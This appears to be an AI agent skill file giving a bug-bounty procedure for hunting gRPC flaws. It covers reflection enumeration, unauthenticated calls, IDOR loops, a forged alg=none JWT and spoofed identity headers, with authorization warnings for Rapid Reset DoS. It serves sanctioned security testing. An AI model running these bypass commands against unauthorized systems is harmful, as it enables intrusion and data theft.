---
name: grpc-hunting
description: "Hunt gRPC vulnerabilities — server reflection enabled (enumerate all services/methods via grpcurl), missing auth / metadata-stripping on internal endpoints, plaintext gRPC over HTTP/2, proto file leakage, gRPC-Web / grpc-gateway transcoding injection, HTTP/2 Rapid Reset (CVE-2023-44487). Use when a target exposes HTTP/2 on 50051/443/8443/9090, grpcurl/grpcui detects reflection, or an Envoy/grpc-gateway proxy fronts a microservice."
capability_id: grpc-hunting
doc_id: grpc-hunting
category: web
vuln_class: auth-bypass
impact_tier: 2
sources:
  - recon-skills/redteam/hunt-grpc
tags: [ssrf, idor]
---

# gRPC Hunting

## Crown Jewel Targets

gRPC reflection enabled = full service catalog enumeration without source code. The highest-value gRPC bugs exploit the architectural assumption that a service is "internal" — auth enforced at the edge proxy, backend trusts any caller that reaches it. Once you reach the backend directly (exposed port, SSRF, proxy bypass), that trust collapses.

**Highest-value findings:**
- **Reflection enabled in production** — `grpc.reflection.v1alpha.ServerReflection` / `grpc.reflection.v1.ServerReflection` lists every method, message, and internal service. Enumeration enabler, not a vuln on its own (see Validation).
- **Missing auth on internal service** — a service designed for east-west microservice traffic exposed externally with no mTLS and no per-method authorization → call privileged methods directly.
- **Edge-auth-only / metadata-stripping** — proxy authenticates user but backend re-trusts proxy-injected headers (`x-user-id`, `x-tenant-id`, `x-forwarded-*`); reach the backend directly or inject those headers via the proxy → impersonate any tenant.
- **Plaintext gRPC (h2c)** — cleartext HTTP/2 on a non-standard port → credential/metadata interception.
- **HTTP/2 Rapid Reset DoS (CVE-2023-44487)** — interleaved HEADERS + immediate RST_STREAM frames bypass `MAX_CONCURRENT_STREAMS` accounting → resource exhaustion. DoS is in scope on almost no program — get explicit written authorization before testing.

## Procedure

### Phase 1 — Fingerprint & Port Discovery

```bash
# Common gRPC ports: 50051 native; 443/8443 TLS+ALPN h2; 9090/8080 h2c
nmap -sV -p 50051,50052,443,9090,8080,8443,6565,9000 $TARGET 2>/dev/null | grep open

# ALPN must negotiate h2 — gRPC cannot run on HTTP/1.1
echo | openssl s_client -alpn h2 -connect $TARGET:443 2>/dev/null | grep -i "ALPN.*h2"

# Native-gRPC fingerprint: HTTP/2 POST to a bogus method returns grpc-status trailer
# (12 = UNIMPLEMENTED) — strong signal it's gRPC
curl -s --http2-prior-knowledge -X POST "http://$TARGET:9090/x.Y/Z" \
  -H "content-type: application/grpc" -o /dev/null -D - | grep -i grpc-status

# TLS-fronted h2 (port 443)
curl -s --http2 -X POST "https://$TARGET/grpc.health.v1.Health/Check" \
  -H "content-type: application/grpc-web+proto" -o /dev/null -D - | grep -i "grpc-status\|content-type"
```

`grpc-status` trailer present => gRPC server (or grpc-gateway/Envoy) is behind that port.

### Phase 2 — Service Enumeration via Reflection

```bash
# Install grpcurl
brew install grpcurl   # or: go install github.com/fullstorydev/grpcurl/cmd/grpcurl@latest

# List services — -plaintext for h2c, -insecure for self-signed TLS
grpcurl -plaintext $TARGET:50051 list
grpcurl -insecure  $TARGET:443   list

# Describe methods and message schemas
grpcurl -plaintext $TARGET:50051 list admin.AdminService
grpcurl -plaintext $TARGET:50051 describe admin.AdminService.DeleteUser
grpcurl -plaintext $TARGET:50051 describe .admin.DeleteUserRequest

# Dump full catalog and triage high-value surfaces
for SVC in $(grpcurl -plaintext $TARGET:50051 list); do
  echo "== $SVC =="; grpcurl -plaintext $TARGET:50051 list "$SVC"
done | tee grpc-catalog.txt
grep -iE 'admin|internal|debug|secret|impersonate|exec|migrate|reset|delete' grpc-catalog.txt
```

**Reflection disabled?** You can still call known methods or rebuild the descriptor set from a leaked `.proto` and pass it with `grpcurl -protoset bundle.bin ...`. Reflection-off is a hardening control, not a security boundary.

### Phase 3 — Call Methods Without Authentication

```bash
# Baseline: call a sensitive method with NO auth metadata
grpcurl -plaintext $TARGET:50051 -d '{}' admin.AdminService/ListUsers

# IDOR across an enumerable id field
for ID in 1 2 3 100 1000 1001; do
  echo "id=$ID"; grpcurl -plaintext $TARGET:50051 \
    -d "{\"user_id\": $ID}" user.UserService/GetUser 2>&1 | head -4
done
```

**gRPC status codes matter more than bytes returned:**
- `OK (0)` + populated response → method executed unauthenticated → finding.
- `Unauthenticated (16)` / `PermissionDenied (7)` → authz enforced; NOT a finding.
- `Unimplemented (12)` → wrong method path.
- `InvalidArgument (3)` → reached and parsed input → method is callable; fix the payload and retry.

### Phase 4 — Auth / Trust-Boundary Bypass

```bash
# (a) Forged bearer / alg=none JWT in authorization metadata
grpcurl -plaintext $TARGET:50051 \
  -H "authorization: Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4iLCJzdWIiOiIxIn0." \
  -d '{}' admin.AdminService/GetConfig

# (b) Proxy-injected identity headers — many gRPC backends trust these unstripped
for H in "x-user-id: 1" "x-authenticated-user: admin" "x-tenant-id: 0" \
         "x-internal-request: true" "x-forwarded-for: 127.0.0.1" \
         "x-envoy-internal: true" "grpc-internal-encoding-request: true"; do
  echo "== $H =="
  grpcurl -plaintext $TARGET:50051 -H "$H" -d '{}' internal.InternalService/GetSecrets 2>&1 | head -3
done

# (c) Binary metadata smuggling — -bin suffix keys are base64-decoded by server
grpcurl -plaintext $TARGET:50051 -H "auth-token-bin: $(printf admin|base64)" \
  -d '{}' admin.AdminService/GetConfig
```

The metadata-stripping bug (b) is the gRPC crown jewel: confirm by sending the spoofed header **directly to the backend port** AND **through the public proxy** — if the proxy forwards `x-user-id` unchanged to the backend, it is exploitable by real external users.

### Phase 5 — Proto File / Schema Discovery

```bash
# Proxies sometimes serve descriptors or swagger
for P in proto api/proto swagger.json openapiv2 service.swagger.json descriptor.pb; do
  S=$(curl -s -o /dev/null -w '%{http_code}' "https://$TARGET/$P")
  [ "$S" != 404 ] && echo "Found: /$P ($S)"
done

# Source repo leakage of .proto definitions
gh search code --owner "$TARGET_ORG" 'syntax = "proto3"' --limit 20 2>/dev/null
gh search code --owner "$TARGET_ORG" 'service ' filename:.proto --limit 20 2>/dev/null

# Rebuild descriptor set from leaked protos and drive API without reflection
protoc --descriptor_set_out=bundle.bin --include_imports -I proto/ proto/*.proto
grpcurl -protoset bundle.bin -plaintext $TARGET:50051 list
```

Proto leakage alone is low severity; its value is unlocking Phases 3–4 against a reflection-disabled target.

### Phase 6 — gRPC-Web / grpc-gateway / JSON-Transcoding Attacks

gRPC reaches browsers through transcoders: Envoy `grpc_web`/`grpc_json_transcoder`, grpc-gateway (REST↔gRPC), or Connect. These translators are the realistic external attack surface and frequently re-expose internal methods.

```bash
# (a) grpc-gateway maps gRPC methods to REST — hit them over plain HTTP/JSON
curl -s -X POST "https://$TARGET/v1/admin/users:list" -H 'content-type: application/json' -d '{}'
curl -s -X POST "https://$TARGET/admin.AdminService/ListUsers" \
  -H 'content-type: application/json' -d '{}'

# (b) gRPC-Web+json (Envoy/Connect) — no manual framing needed
curl -s "https://$TARGET/user.UserService/GetUser" \
  -H 'content-type: application/grpc-web+json' -H 'x-grpc-web: 1' \
  -d '{"user_id": 1}'

# (c) Connect protocol — plain JSON POST, no framing
curl -s "https://$TARGET/user.UserService/GetUser" \
  -H 'content-type: application/json' -H 'connect-protocol-version: 1' \
  -d '{"user_id": 1}'
```

Confirm each transcoded route returns `OK` with sensitive data AND is reachable as an unauthenticated/low-priv user (not just from inside the mesh).

### Phase 7 — HTTP/2 Rapid Reset (CVE-2023-44487) — Authorization-Gated

DoS is out of scope on the overwhelming majority of programs. Do NOT run this without explicit written permission and an agreed window. Prefer version-fingerprinting over live testing:

```bash
# Fingerprint the HTTP/2 implementation and version
curl -sI --http2 https://$TARGET/ | grep -i '^server:'
# Patched: nghttp2 >=1.57.0, Go net/http 2023-10 patch, Envoy >=1.27.1, grpc-go >=1.56.3
```

Report a version-confirmed mitigation gap rather than a benchmark slowdown. "Server got slower under load" is not proof of CVE-2023-44487.

## Pitfalls

- **Reflection off != secure.** A target with reflection disabled is NOT necessarily safe — you can still call known methods by name or use `-protoset` with leaked protos. Never conclude "no reflection = nothing to find."
- **Non-empty response != success.** A non-empty gRPC response body can still encode an error frame. Always check the `grpc-status` trailer is `0` (OK). Run `grpcurl -v` to see trailers explicitly.
- **Reflection + health endpoints are often intentionally public.** `grpc.reflection.*` and `grpc.health.v1.Health` being reachable is at most Medium on its own — many vendors ship reflection deliberately. The finding is the *sensitive* service you can then call without auth (Phase 3).
- **h2load / ghz are load benchmarkers, NOT rapid-reset testers.** They do not interleave HEADERS+RST_STREAM and cannot prove CVE-2023-44487. Use `secengjeff/rapidresetclient` or version-matching.
- **Metadata spoofing reachability.** A bug reachable only by hitting an internal `:50051` via SSRF has different severity than one exploitable through the public proxy. State the exact attack path in your report.
- **Distinguish "no auth" from "auth not required for this method."** Prove the bug with an authenticated-vs-unauthenticated state delta — the same RPC returns another user's private data, or a mutating admin RPC executes.

## Verification

1. **Status-code gate first.** `grpc-status: 0` (OK) = success. `Unauthenticated (16)` or `PermissionDenied (7)` = auth works, close the candidate. Re-run with `grpcurl -v` and read all trailers.
2. **Prove a side-effect for mutating RPCs.** Re-read the changed state (fetch the deleted/modified resource) to confirm the action executed.
3. **Metadata-stripping: test through the public proxy.** Prove the spoofed header (`x-user-id`, `x-tenant-id`) is forwarded by the edge proxy to the backend — not just that the backend accepts it when you call it directly.
4. **Transcoded routes: verify external reachability.** Confirm the grpc-gateway / gRPC-Web route is reachable unauthenticated from outside the service mesh, not only from inside.
5. **SSRF via RPC URL parameters.** If a method accepts a URL or host argument, use a Burp Collaborator subdomain payload and confirm DNS+HTTP interaction before claiming SSRF. No interaction = no SSRF.
6. **Severity guide:**
   - Sensitive/admin RPC callable without auth, side-effect proven → Critical
   - Proxy-forwarded metadata spoofing → cross-tenant impersonation → Critical
   - IDOR / mass PII via enumerable RPC → High
   - Internal service externally reachable via transcoder or open port → High
   - Plaintext h2c leaking bearer metadata → High
   - Reflection exposing non-public service catalog → Medium (enabler)
   - Proto/descriptor leak, no callable sensitive method → Low
